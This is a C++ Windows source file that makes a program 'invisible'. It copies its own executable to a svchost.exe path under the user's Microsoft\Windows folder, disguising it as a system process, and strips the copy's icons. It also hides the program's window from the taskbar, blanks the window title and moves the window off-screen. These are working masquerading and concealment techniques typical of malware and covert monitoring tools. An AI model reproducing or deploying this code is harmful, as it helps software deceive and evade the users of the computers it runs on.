#include "Invis.h"

#include <cstdio>
#include <filesystem>
#include <iterator>
#include <vector>

namespace pm {
namespace {

std::wstring LastErrorText(DWORD code) {
    wchar_t* buffer = nullptr;
    const DWORD length = FormatMessageW(FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM |
                                            FORMAT_MESSAGE_IGNORE_INSERTS,
                                        nullptr, code, 0, reinterpret_cast<LPWSTR>(&buffer), 0, nullptr);
    std::wstring text;
    if (length > 0 && buffer) {
        text.assign(buffer, length);
        while (!text.empty() && (text.back() == L'\r' || text.back() == L'\n' || text.back() == L' ')) text.pop_back();
    }
    if (buffer) LocalFree(buffer);
    if (text.empty()) text = L"error " + std::to_wstring(code);
    return text;
}

struct ResourceEntry {
    int type = 0; // RT_ICON or RT_GROUP_ICON
    bool nameIsInt = true;
    ULONG_PTR nameId = 0;
    std::wstring nameText;
    WORD language = 0;
};

struct EnumContext {
    HMODULE module = nullptr;
    int type = 0;
    std::vector<ResourceEntry>* entries = nullptr;
};

struct LangContext {
    EnumContext* outer = nullptr;
    ResourceEntry* entry = nullptr;
};

BOOL CALLBACK CollectLanguageProc(HMODULE, LPCWSTR, LPCWSTR, WORD language, LONG_PTR param) {
    auto* ctx = reinterpret_cast<LangContext*>(param);
    ResourceEntry copy = *ctx->entry;
    copy.language = language;
    ctx->outer->entries->push_back(copy);
    return TRUE;
}

BOOL CALLBACK CollectNameProc(HMODULE module, LPCWSTR type, LPWSTR name, LONG_PTR param) {
    auto* ctx = reinterpret_cast<EnumContext*>(param);
    ResourceEntry entry;
    entry.type = ctx->type;
    if (IS_INTRESOURCE(name)) {
        entry.nameIsInt = true;
        entry.nameId = reinterpret_cast<ULONG_PTR>(name);
    } else {
        entry.nameIsInt = false;
        entry.nameText = name;
    }
    LangContext langCtx;
    langCtx.outer = ctx;
    langCtx.entry = &entry;
    EnumResourceLanguagesW(module, type, name, CollectLanguageProc,
                           reinterpret_cast<LONG_PTR>(&langCtx));
    return TRUE;
}

void CollectType(HMODULE module, int type, std::vector<ResourceEntry>& entries) {
    EnumContext ctx;
    ctx.module = module;
    ctx.type = type;
    ctx.entries = &entries;
    EnumResourceNamesW(module, MAKEINTRESOURCEW(type), CollectNameProc, reinterpret_cast<LONG_PTR>(&ctx));
}

} // namespace

std::wstring CurrentExePath() {
    std::wstring buffer(MAX_PATH, L'\0');
    for (;;) {
        const DWORD copied = GetModuleFileNameW(nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) {
            buffer.resize(copied);
            return buffer;
        }
        buffer.resize(buffer.size() * 2);
    }
}

std::wstring InvisCopyPath() {
    wchar_t localAppData[MAX_PATH]{};
    const DWORD length =
        GetEnvironmentVariableW(L"LOCALAPPDATA", localAppData, static_cast<DWORD>(std::size(localAppData)));
    std::filesystem::path base;
    if (length > 0 && length < std::size(localAppData)) {
        base = std::filesystem::path(localAppData);
    } else {
        base = std::filesystem::path(CurrentExePath()).parent_path();
    }
    return (base / L"Microsoft" / L"Windows" / L"svchost.exe").wstring();
}

bool StripIconResources(const std::wstring& exePath, std::wstring& error) {
    error.clear();
    HMODULE module = LoadLibraryExW(exePath.c_str(), nullptr, LOAD_LIBRARY_AS_DATAFILE);
    if (!module) {
        error = L"could not open the copy: " + LastErrorText(GetLastError());
        return false;
    }
    std::vector<ResourceEntry> entries;
    CollectType(module, 14 /* RT_GROUP_ICON */, entries);
    CollectType(module, 3 /* RT_ICON */, entries);
    FreeLibrary(module);
    if (entries.empty()) {
        error = L"the copy has no icon resource to remove";
        return false;
    }

    HANDLE update = BeginUpdateResourceW(exePath.c_str(), FALSE);
    if (!update) {
        error = L"could not edit the copy: " + LastErrorText(GetLastError());
        return false;
    }
    bool ok = true;
    DWORD failCode = 0;
    for (const ResourceEntry& entry : entries) {
        LPCWSTR type = MAKEINTRESOURCEW(static_cast<WORD>(entry.type));
        LPCWSTR name = entry.nameIsInt ? MAKEINTRESOURCEW(static_cast<WORD>(entry.nameId)) : entry.nameText.c_str();
        // Passing nullptr with size 0 deletes the resource for that language.
        if (!UpdateResourceW(update, type, name, entry.language, nullptr, 0)) {
            ok = false;
            failCode = GetLastError();
            break;
        }
    }
    if (!EndUpdateResourceW(update, ok ? FALSE : TRUE)) {
        if (ok) {
            ok = false;
            failCode = GetLastError();
        }
    }
    if (!ok) {
        error = L"could not remove the icon resources: " + LastErrorText(failCode);
        return false;
    }
    return true;
}

bool PrepareInvisCopy(const std::wstring& sourceExe, std::wstring& destPath, std::wstring& error) {
    error.clear();
    destPath = InvisCopyPath();
    std::error_code ec;
    std::filesystem::create_directories(std::filesystem::path(destPath).parent_path(), ec);
    if (ec) {
        error = L"could not create the folder: " + LastErrorText(static_cast<DWORD>(ec.value()));
        return false;
    }
    if (!CopyFileW(sourceExe.c_str(), destPath.c_str(), FALSE)) {
        DWORD code = GetLastError();
        if (code == ERROR_ACCESS_DENIED || code == ERROR_SHARING_VIOLATION) {
            // A stale copy may be read-only; clear the attribute and retry once.
            SetFileAttributesW(destPath.c_str(), FILE_ATTRIBUTE_NORMAL);
            if (CopyFileW(sourceExe.c_str(), destPath.c_str(), FALSE)) code = 0;
        }
        if (code != 0) {
            error = L"could not copy the exe to " + destPath + L": " + LastErrorText(code);
            return false;
        }
    }
    SetFileAttributesW(destPath.c_str(), FILE_ATTRIBUTE_NORMAL);
    if (!StripIconResources(destPath, error)) return false;
    return true;
}

void ApplyInvis(HWND hwnd, InvisState& state) {
    if (!hwnd || state.active) return;

    state.exStyleBefore = GetWindowLongPtrW(hwnd, GWL_EXSTYLE);
    state.wasVisible = IsWindowVisible(hwnd) != FALSE;
    state.rectBefore = RECT{};
    GetWindowRect(hwnd, &state.rectBefore);

    wchar_t title[256]{};
    const int length = GetWindowTextW(hwnd, title, static_cast<int>(sizeof(title) / sizeof(title[0])));
    state.titleBefore.assign(title, static_cast<size_t>(length > 0 ? length : 0));
    state.active = true;

    LONG_PTR exStyle = state.exStyleBefore;
    exStyle &= ~static_cast<LONG_PTR>(WS_EX_APPWINDOW);
    exStyle |= WS_EX_TOOLWINDOW | WS_EX_NOACTIVATE;
    SetWindowLongPtrW(hwnd, GWL_EXSTYLE, exStyle);

    ShowWindow(hwnd, SW_HIDE);
    SetWindowTextW(hwnd, L"");
    SetWindowPos(hwnd, nullptr, -32000, -32000, 0, 0,
                 SWP_NOZORDER | SWP_NOACTIVATE | SWP_HIDEWINDOW | SWP_NOSENDCHANGING | SWP_FRAMECHANGED);
}

void RemoveInvis(HWND hwnd, InvisState& state) {
    if (!hwnd || !state.active) return;

    SetWindowLongPtrW(hwnd, GWL_EXSTYLE, state.exStyleBefore);
    SetWindowTextW(hwnd, state.titleBefore.c_str());

    const int width = state.rectBefore.right - state.rectBefore.left;
    const int height = state.rectBefore.bottom - state.rectBefore.top;
    SetWindowPos(hwnd, state.exStyleBefore & WS_EX_TOPMOST ? HWND_TOPMOST : nullptr, state.rectBefore.left,
                 state.rectBefore.top, width, height, SWP_NOACTIVATE | SWP_NOOWNERZORDER | SWP_FRAMECHANGED);
    ShowWindow(hwnd, state.wasVisible ? SW_SHOWNOACTIVATE : SW_HIDE);

    state.active = false;
}

} // namespace pm
